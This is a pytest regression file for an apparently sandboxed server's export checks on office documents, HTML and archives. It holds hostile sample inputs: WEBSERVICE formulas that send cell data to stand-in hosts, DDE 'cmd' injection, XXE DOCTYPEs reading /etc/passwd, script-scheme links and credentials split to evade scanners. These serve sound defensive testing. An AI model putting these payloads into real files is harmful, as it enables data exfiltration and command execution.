from __future__ import annotations

import pytest


async def test_pivot_tags_manifests_and_flat_open_documents(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Opus 5.6 v12 regressions (attack repros AND benign counterparts) through real `server.create()` tools:
    - H-1: audits run in short-lived threads (libxml2 frees its per-thread `xmlDict`); PI and name-length caps
    - H-2: O(N) ODF condition auditing (`a-a-...`, unclosed/nested `is-true-formula(`, unclosed `[`)
    - M-1: PivotTable captions with 5,000+ items, trailing spaces, numeric items, and `[`/`]`/`|`
    - L-1: credentials split by markup that XML and HTML5 parsers tokenize differently
    - L-2: the standard OASIS manifest DOCTYPE (macOS `textutil`), and nothing else
    - L-3: prefixed ZIP with a 62 KB comment + 10 KB of NUL padding
    - L-4: Writer string literals holding URLs/pipes and Impress `#Q1..Q2` slide links
    - L-5: flat ODF behind a prolog of any length, in every container"""
    import asyncio
    import contextlib
    import contextvars
    import gzip
    import io
    import tarfile
    import threading
    import time
    import zipfile
    from types import SimpleNamespace
    from xml.sax.saxutils import quoteattr

    from sandbox_mcp import server as srv_mod
    from sandbox_mcp.export_checks import cancelling, text_scanner, xml_text
    from sandbox_mcp.export_checks import limits as server_limits
    from sandbox_mcp.office.audit import (
        flat_odf,
        ods_conditions,
        ods_formulas,
        xlsx_parts,
        xml_guard,
        xml_guard_limits,
    )
    from sandbox_mcp.office.audit import limits as office_limits

    files: dict[str, bytes] = {}

    class _Core:
        async def runtime_config(self, **_kw):
            return {}

        async def create_artifact(self, **_kw):
            return "art_1"

        async def record_reads(self, *_a, **_kw):
            return None

        async def check_tool_approval(self, *_a, **_kw):
            return {"status": "ok"}

    class _Backend:
        async def get_file(self, _handle, path, **_kw):
            return files[path]

        async def run(self, *_a, **_kw):
            return SimpleNamespace(exit_code=0, stdout="", stderr="")

    class _Store:
        url = "postgresql://unused"

        async def event(self, *_a, **_kw):
            return None

    class _Artifacts:
        async def put(self, _space, _epoch, name, _data):
            return f"mem://{name}"

    mcp_server = srv_mod.create(
        core=_Core(),
        backend=_Backend(),
        store=_Store(),
        artifacts=_Artifacts(),
        snapshots=object(),
    )
    claims = SimpleNamespace(space="spc_1", epoch=1, task_id="tsk_1", root_task="tsk_1", sub="u1")
    fake_held = SimpleNamespace(
        session_id="ses_1",
        sandbox_id="sbx_1",
        handle="h_1",
        notice=None,
        sandbox={"template": "python", "backend": "local"},
        session={"state": "ready"},
    )

    @contextlib.asynccontextmanager
    async def _use(*_a, **_kw):
        yield fake_held

    async def _noop_async(*_a, **_kw):
        return []

    async def _check(_tool):
        return SimpleNamespace(claims=claims, permitted=[])

    mcp_server._sessions.use = _use
    mcp_server._sessions.taint = _noop_async
    mcp_server._sessions.sync_reads = _noop_async
    tools = {n: mcp_server._tool_manager._tools[n].fn for n in ("export", "snapshot")}
    for fn in tools.values():
        for cell in fn.__closure__ or ():
            if cell.cell_contents.__class__.__name__ == "Guard":
                cell.cell_contents.check = _check

    async def _export(name: str, data: bytes) -> str | None:
        """Return the refusal message, or `None` when the export succeeded."""
        files[name] = data
        res = await tools["export"](path=name, name=None)
        return res.content[0].text if res.is_error else None

    async def _snapshot(members: dict[str, bytes]) -> str | None:
        files[".conclave/snapshot.tgz"] = gzip.compress(_tar(members))
        res = await tools["snapshot"]()
        return res.content[0].text if res.is_error else None

    def _zip(entries: dict[str, str | bytes], *, comment: bytes = b"") -> bytes:
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as zf:
            for name, body in entries.items():
                zf.writestr(name, body)
            zf.comment = comment
        return buf.getvalue()

    def _tar(entries: dict[str, bytes], mode: str = "w") -> bytes:
        buf = io.BytesIO()
        with tarfile.open(fileobj=buf, mode=mode) as tf:
            for name, body in entries.items():
                ti = tarfile.TarInfo(name)
                ti.size = len(body)
                tf.addfile(ti, io.BytesIO(body))
        return buf.getvalue()

    ss_ns = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"
    content_types = '<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"/>'
    manifest = '<manifest:manifest xmlns:manifest="urn:oasis:names:tc:opendocument:xmlns:manifest:1.0"/>'
    odf_ns = (
        " ".join(
            f'xmlns:{p}="urn:oasis:names:tc:opendocument:xmlns:{p}:1.0"'
            for p in ("office", "table", "text", "presentation")
        )
        + ' xmlns:xlink="http://www.w3.org/1999/xlink"'
    )

    def _xlsx(sheet: str | bytes) -> bytes:
        return _zip({"[Content_Types].xml": content_types, "xl/worksheets/sheet1.xml": sheet})

    def _odf(kind: str, body: str, *, manifest_xml: str = manifest) -> bytes:
        return _zip(
            {
                "mimetype": f"application/vnd.oasis.opendocument.{kind}",
                "META-INF/manifest.xml": manifest_xml,
                "content.xml": f"<office:document-content {odf_ns}><office:body><office:{kind}>{body}</office:{kind}>"
                "</office:body></office:document-content>",
            }
        )

    ctx_var: contextvars.ContextVar[str] = contextvars.ContextVar("v12", default="unset")
    ctx_var.set("copied")
    workers: list[threading.Thread] = []

    def _probe(value: int, *, extra: int) -> tuple[int, str]:
        workers.append(threading.current_thread())
        return value + extra, ctx_var.get()

    for _ in range(3):
        assert await cancelling._run_in_fresh_thread(_probe, 1, extra=2) == (3, "copied")
        workers[-1].join(timeout=5)
        assert not workers[-1].is_alive()
    assert len({id(t) for t in workers}) == 3
    assert all(t.daemon and t is not threading.main_thread() for t in workers)

    def _raise(exc: BaseException) -> None:
        raise exc

    with pytest.raises(ValueError, match="boom"):
        await cancelling._run_in_fresh_thread(_raise, ValueError("boom"))
    with pytest.raises(RuntimeError):
        await cancelling._run_in_fresh_thread(_raise, StopIteration())

    started, gate = threading.Event(), threading.Event()

    def _wait_for_gate() -> str:
        started.set()
        gate.wait(10)
        return "done"

    audit = asyncio.ensure_future(cancelling._run_in_fresh_thread(_wait_for_gate))
    released: list[bool] = []
    audit.add_done_callback(lambda _f: released.append(True))
    outer = asyncio.ensure_future(asyncio.wait_for(asyncio.shield(audit), 0.05))
    with pytest.raises(TimeoutError):
        await outer
    assert started.is_set() and not released
    gate.set()
    assert await audit == "done"
    await asyncio.sleep(0)
    assert released

    async def _no_pool(*_a, **_kw):
        raise AssertionError("audits must not run on pooled threads")

    monkeypatch.setattr(cancelling.asyncio, "to_thread", _no_pool)
    assert await _export("ok.xlsx", _xlsx(f'<worksheet xmlns="{ss_ns}"/>')) is None
    assert await _snapshot({"./a.csv": b"a,b\n1,2\n"}) is None

    many_pis = "".join(f"<?p{i}?>" for i in range(xml_guard_limits._MAX_XML_PIS + 1))
    assert "processing instructions" in (await _export("pi.xlsx", _xlsx(f"<r>{many_pis}</r>")) or "")
    assert (
        await _export("pi_ok.xlsx", _xlsx('<?mso-application progid="Excel.Sheet"?>' + "<?p?>" * 50 + "<r/>"))
        is None
    )
    long_name = "t" * (xml_guard_limits._MAX_XML_NAME_LEN + 1)
    for bad_xml in (f"<r><{long_name}/></r>", f'<r {long_name}="1"/>', f'<x:{long_name} xmlns:x="urn:x"/>'):
        assert "oversized XML name" in (await _export("name.xlsx", _xlsx(bad_xml)) or "")
        for part in ("[Content_Types].xml", "_rels/.rels"):
            pkg = {
                "[Content_Types].xml": content_types,
                "xl/workbook.xml": f'<workbook xmlns="{ss_ns}"/>',
                part: bad_xml,
            }
            assert "oversized XML name" in (await _export("name.xlsx", _zip(pkg)) or ""), part
    assert (
        await _export("name_ok.xlsx", _xlsx(f"<r><{'t' * xml_guard_limits._MAX_XML_NAME_LEN}/></r>")) is None
    )

    def _cond(expr: str) -> bytes:
        return _odf("spreadsheet", f"<table:content-validation table:condition={quoteattr(expr)}/>")

    t0 = time.perf_counter()
    for bomb in ("a-" * 62_000, "is-true-formula(" * 7_800):
        assert ods_conditions._audit_ods_condition(bomb, safe_names_lower=set()) == "oversized ODF condition"
    ods_conditions._audit_ods_condition("a-" * 8_000, safe_names_lower=set())
    assert "unclosed call" in (
        ods_conditions._audit_ods_condition("is-true-formula(" * 1_000, safe_names_lower=set()) or ""
    )
    assert "unclosed" in (ods_conditions._audit_ods_condition("[" * 16_000, safe_names_lower=set()) or "")
    calls = ("is-true-formula", "formula-is")
    assert ods_formulas._extract_balanced_call_bodies("is-true-formula(" * 7_800, calls) is None
    nested = "is-true-formula(" * 7_800 + ")" * 7_800
    assert ods_formulas._extract_balanced_call_bodies(nested, calls) == [nested[16:-1]]
    ods_formulas._audit_ooow_formula("a-" * 8_000)
    ods_formulas._audit_smil_anim_formula("a-" * 8_000)
    assert time.perf_counter() - t0 < 0.5
    assert ods_formulas._extract_balanced_call_bodies(
        'is-true-formula(A(")") ) and formula-is([.B1]=")")', calls
    ) == [
        'A(")") ',
        '[.B1]=")"',
    ]
    for evil in (
        'cell-content()>1-WEBSERVICE("http://x/"&[.A1])',
        "cell-content()>1.-WEBSERVICE([.A1])",
        'is-true-formula(WEBSERVICE("http://x/"))',
        "is-true-formula(1) and is-true-formula(2",
    ):
        assert await _export("c.ods", _cond(evil)) is not None, evil
    assert "disallowed function" in (ods_formulas._audit_ooow_formula("ooow:1-DDE(2)") or "")
    assert "disallowed function" in (ods_formulas._audit_smil_anim_formula("1-DDE(2)") or "")
    for fine in (
        "of:is-true-formula(SUM([.A1:.B2])>MAX(3;4))",
        "of:cell-content-is-between(1,10)",
        'cell-content-is-in-list("a (b";"it\'s [x")',
        "cell-content()>-SUM([.A1:.A3])",
        "formula-is(['a\"b'.A1]=1)",
    ):
        assert await _export("c.ods", _cond(fine)) is None, fine

    def _pivot(fields: str, formula: str, *, item: str | None = None) -> bytes:
        calc = (
            f"<calculatedItems><calculatedItem formula={quoteattr(item)}/></calculatedItems>" if item else ""
        )
        return _zip(
            {
                "[Content_Types].xml": content_types,
                "xl/pivotCache/pivotCacheDefinition1.xml": f'<pivotCacheDefinition xmlns="{ss_ns}"><cacheFields>{fields}'
                f'<cacheField name="Calc" formula={quoteattr(formula)}/></cacheFields>{calc}</pivotCacheDefinition>',
            }
        )

    qty = '<cacheField name="Qty"/>'
    crowd = "".join(f'<s v="item {i}"/>' for i in range(office_limits._MAX_DEFINED_NAMES + 1_000))
    years = '<cacheField name="Year"><sharedItems><n v="2024"/><n v="2023.0"/><d v="2024-01-31T00:00:00"/></sharedItems></cacheField>'
    for pivot in (
        _pivot(
            f'<cacheField name="C"><sharedItems>{crowd}</sharedItems></cacheField><cacheField name="Revenue"/>{qty}',
            "Revenue/Qty",
        ),
        _pivot(f'<cacheField name="Revenue "/>{qty}', "'Revenue '/Qty+Revenue"),
        _pivot(f'<cacheField name="Rev [USD]"/><cacheField name="A|B"/>{qty}', "'Rev [USD]'/Qty+'A|B'"),
        _pivot(years + qty, "Qty*2", item="'2024'-'2023'+'2024-01-31T00:00:00'"),
    ):
        assert await _export("p.xlsx", pivot) is None
        with zipfile.ZipFile(io.BytesIO(pivot)) as zf:
            assert xlsx_parts._audit_xlsx_xml_formulas({n: zf.read(n) for n in zf.namelist()}) == []
    for pivot in (
        _pivot(qty, "'Rev [USD]'/Qty"),
        _pivot(f'<cacheField name="WEBSERVICE"/>{qty}', "'WEBSERVICE'(\"http://x\")"),
        _pivot(f'<cacheField name="[b.xlsx]S"/>{qty}', "'[b.xlsx]S'!A1*Qty"),
        _pivot('<cacheField name="cmd"/>', "cmd|'/c calc'!A0"),
        _pivot('<cacheField name="http://x"/>', "'http://x'"),
        _pivot('<cacheField name="\\\\h\\s"/>', "'\\\\h\\s'"),
    ):
        assert await _export("p.xlsx", pivot) is not None

    left, right = "AKIAIOSF", "ODNN7EXAMPLE"
    split = f'{left}<i title=">"></i>{right}'
    for markup in (
        f"<<b></b>a {split} >",
        f"<<!--x-->a {split} >",
        f"<?x >{split}",
        f"<?x >{split}<?y?>",
        f"<!-->{split}",
        f"<!-->{split}<!--x-->",
        f"<!--->{split}",
        f"<!--a--!>{split}",
        f'<!x " >{split}',
        f'</b " >{split}',
        f'<b a=x">{split}',
        f'<b =">{split}',
        f'<y " {split}',
        f'<!DOCTYPE html PUBLIC ">{split}',
        f'<y " {left}<i title="-->"></i>{right}',
        f'<!--x--><y " {left}<i title="--!>"></i>{right}',
        f'<!-->{left}<b title="x>y<a"></i>{right}',
        f'<b title="x>y<a">{split}',
        f"{left}</b a='>'>{right}",
        f"{left}<?p a>b?>{right}",
        f"{left}<!--> x -->{right}",
        f"{left}<![CDATA[>{right}",
        f"{left}<![CDATA[]]>{right}",
    ):
        assert "credential" in (await _export("x.html", markup.encode()) or ""), markup
        for cut in range(0, len(markup), 7):
            lead = b"<p>x</p>".ljust(server_limits._SCAN_CHUNK_BYTES - cut)
            assert "credential" in (
                xml_text._scan_export_normalized(lead + markup.encode() + b"<p>y</p>") or ""
            ), (markup, cut)
    benign_html = '<!DOCTYPE html><html><!-- a --><p title=">">AKIA IOSF</p><b a=x">1 < 2</b><!--></html>'
    assert await _export("x.html", benign_html.encode()) is None
    for opener in ('<b a="', "<b a='", "<b ", "<b a", "<b a=", "<b a=x", "</b ", "<!--", "<?x", "<!x"):
        for filler in ("x", " ", "x "):
            long_token = opener + filler * 200_000
            for tail in (
                f'">{split}',
                f"'>{split}",
                f'=">">{split}',
                f"-->{split}",
                f'?>{left}<i a=">">{right}',
            ):
                whole = long_token + tail
                got = text_scanner._IncrementalTextScanner("utf-8")
                pieces = [got._strip_html(whole[i : i + 65_536]) for i in range(0, len(whole), 65_536)]
                assert "".join(pieces) == text_scanner._IncrementalTextScanner("utf-8")._strip_html(whole)
                pieces = [got._strip_xml(whole[i : i + 65_536]) for i in range(0, len(whole), 65_536)]
                assert "".join(pieces) == text_scanner._IncrementalTextScanner("utf-8")._strip_xml(whole)
    for flood in (b"<a", b'<a"', b"<!--", b"<?", b'<b a="', b"<<b>", b'</b " >', b"<!---->", b"<b a= "):
        t0 = time.perf_counter()
        assert xml_text._scan_export_normalized((flood * (9_000_000 // len(flood) + 1))[:9_000_000]) is None
        assert time.perf_counter() - t0 < 5.0, f"non-linear on {flood!r}"

    doctype = '<!DOCTYPE manifest:manifest PUBLIC "-//OpenOffice.org//DTD Manifest 1.0//EN" "Manifest.dtd">'
    para = "<text:p>hi</text:p>"
    xml_decl = '<?xml version="1.0" encoding="UTF-8"?>\n'
    assert await _export("m.odt", _odf("text", para, manifest_xml=xml_decl + doctype + manifest)) is None
    for bad_dt in (
        doctype[:-1] + ' [<!ENTITY a "b">]>',
        doctype.replace('"Manifest.dtd"', '"http://evil/Manifest.dtd"'),
        doctype + doctype,
        doctype + '<!ENTITY a "b">',
        "<!DOCTYPE manifest:manifest>",
        '<!DOCTYPE manifest:manifest SYSTEM "file:///etc/passwd">',
    ):
        assert "DOCTYPE" in (
            await _export("m.odt", _odf("text", para, manifest_xml=bad_dt + manifest)) or ""
        ), bad_dt
    in_content = {
        "META-INF/manifest.xml": manifest,
        "content.xml": f"{doctype}<office:document-content {odf_ns}/>",
    }
    assert "DOCTYPE" in (await _export("m.odt", _zip(in_content)) or "")
    in_ooxml = {
        "[Content_Types].xml": content_types,
        "xl/workbook.xml": f'{doctype}<workbook xmlns="{ss_ns}"/>',
    }
    assert "DOCTYPE" in (await _export("m.xlsx", _zip(in_ooxml)) or "")

    class _Dribble(io.BytesIO):
        """Return one byte per read so every declaration straddles reads."""

        def read(self, size: int | None = -1) -> bytes:
            return super().read(1 if size else 0)

    def _drain(raw: str, *, allow: bool) -> None:
        guard = xml_guard._SafeXmlGuardStream(_Dribble(raw.encode()), allow_odf_manifest_doctype=allow)
        while guard.read(65_536):
            pass

    _drain(xml_decl + doctype + manifest, allow=True)
    for raw, allow in ((doctype + manifest, False), (doctype + doctype, True), (doctype[:-1] + " [", True)):
        with pytest.raises(ValueError, match="DOCTYPE"):
            _drain(raw, allow=allow)

    secret = {"k.txt": left + right}
    for comment in (b"c" * 62_000, b"PK\x05\x06" + b"c" * 62_000):
        hidden = b"MZ" + b"x" * 300 + _zip(secret, comment=comment) + b"\x00" * 10_240
        for name, data in (
            ("h.bin", hidden),
            ("h.zip", _zip({"a.bin": hidden})),
            ("h.tar", _tar({"a.bin": hidden})),
            ("h.tar.gz", _tar({"a.bin": hidden}, "w:gz")),
            ("h.gz", gzip.compress(hidden)),
            ("h.xlsx", _zip({"[Content_Types].xml": content_types, "xl/media/i.png": hidden})),
        ):
            assert await _export(name, data) is not None, name
        assert await _snapshot({"./a.bin": hidden}) is not None
        assert await _snapshot({"./a.zip": _zip({"a.bin": hidden})}) is not None
    padded = b"\x7fELF" + b"data" * 40_000 + b"\x00" * 10_240
    assert await _export("plain.bin", padded) is None
    assert await _snapshot({"./plain.bin": padded}) is None

    def _writer(formula: str) -> bytes:
        return _odf("text", f"<text:p><text:expression text:formula={quoteattr(formula)}/></text:p>")

    def _slide_link(href: str) -> bytes:
        attrs = f'presentation:action="show" xlink:href={quoteattr(href)}'
        return _odf("presentation", f"<presentation:event-listener {attrs}/>")

    for formula in ('ooow:"http://acme.com"', 'ooow:"a|b"', 'ooow:"#1 ""x"""'):
        assert await _export("w.odt", _writer(formula)) is None, formula
    for formula in (
        'ooow:WEBSERVICE("http://acme.com")',
        "ooow:http://acme.com",
        "ooow:cmd|x",
        'ooow:"a',
        'ooow:"a"|b',
    ):
        assert await _export("w.odt", _writer(formula)) is not None, formula
    assert await _export("s.odp", _slide_link("#Q1..Q2")) is None
    for href in ("#http://x", "../a", "..", "#a\\b", "#file:x", "#javascript:x", "#vnd.sun.star.script:x"):
        assert await _export("s.odp", _slide_link(href)) is not None, href

    evil_doc = (
        f'<office:document {odf_ns} office:mimetype="application/vnd.oasis.opendocument.spreadsheet"><office:body>'
        "<office:spreadsheet><table:table><table:table-row><table:table-cell "
        'table:formula="of:=WEBSERVICE(&quot;http://evil/&quot;)"/></table:table-row></table:table>'
        "</office:spreadsheet></office:body></office:document>"
    )
    good_doc = evil_doc.replace("WEBSERVICE(&quot;http://evil/&quot;)", "SUM([.A1:.A3])")
    prologs = (
        "<!--" + "x>" * 50_000 + "-->",
        "<?p " + "y" * 20_000 + "?>",
        " \n" * 10_000,
        "<?a?>\n<!--b-->" * 5_000,
    )
    for prolog in prologs:
        for enc in ("utf-8", "utf-16"):
            for doc, blocked in ((evil_doc, True), (good_doc, False)):
                raw_doc = (prolog + doc).encode(enc)
                assert flat_odf.looks_like_flat_odf_bytes(raw_doc)
                assert flat_odf.stream_looks_like_flat_odf(raw_doc[:7], io.BytesIO(raw_doc[7:]))
                for name, data in (
                    ("f.xml", raw_doc),
                    ("f.zip", _zip({"a.xml": raw_doc})),
                    ("f.tar", _tar({"a.xml": raw_doc})),
                    ("f.tar.gz", _tar({"a.xml": raw_doc}, "w:gz")),
                    ("f.xml.gz", gzip.compress(raw_doc)),
                ):
                    assert (await _export(name, data) is not None) is blocked, (prolog[:8], enc, name)
    assert await _export("f.xml", evil_doc.replace("urn:oasis", "urn:oasi&#0115;").encode()) is not None
    entity_ns = evil_doc.replace("urn:oasis:names:tc:open", "&u;").replace("application/vnd.oasis.open", "x")
    assert await _export("f.xml", f'<!DOCTYPE a [<!ENTITY u "urn:oasis:">]>{entity_ns}'.encode()) is not None

    t0 = time.perf_counter()
    for other in (
        b"",
        b"<",
        b"plain text urn:oasis:names:tc:opendocument",
        b"\x89PNG\r\n" + b"\x00" * 9_000_000,
        b"<?xml version='1.0'?><!-- c --><root>" + b"<a/>" * 2_000_000 + b"</root>",
        b"<!DOCTYPE html><html><body>urn:oasis:names:tc:opendocument</body></html>",
        b"<!---->" * 1_000_000,
        b"<!--" + b"x" * 9_000_000,
        b"<document/>",
    ):
        assert not flat_odf.looks_like_flat_odf_bytes(other)
    assert time.perf_counter() - t0 < 2.0
    assert await _export("n.xml.gz", gzip.compress(prologs[0].encode() + b"<root/>")) is None
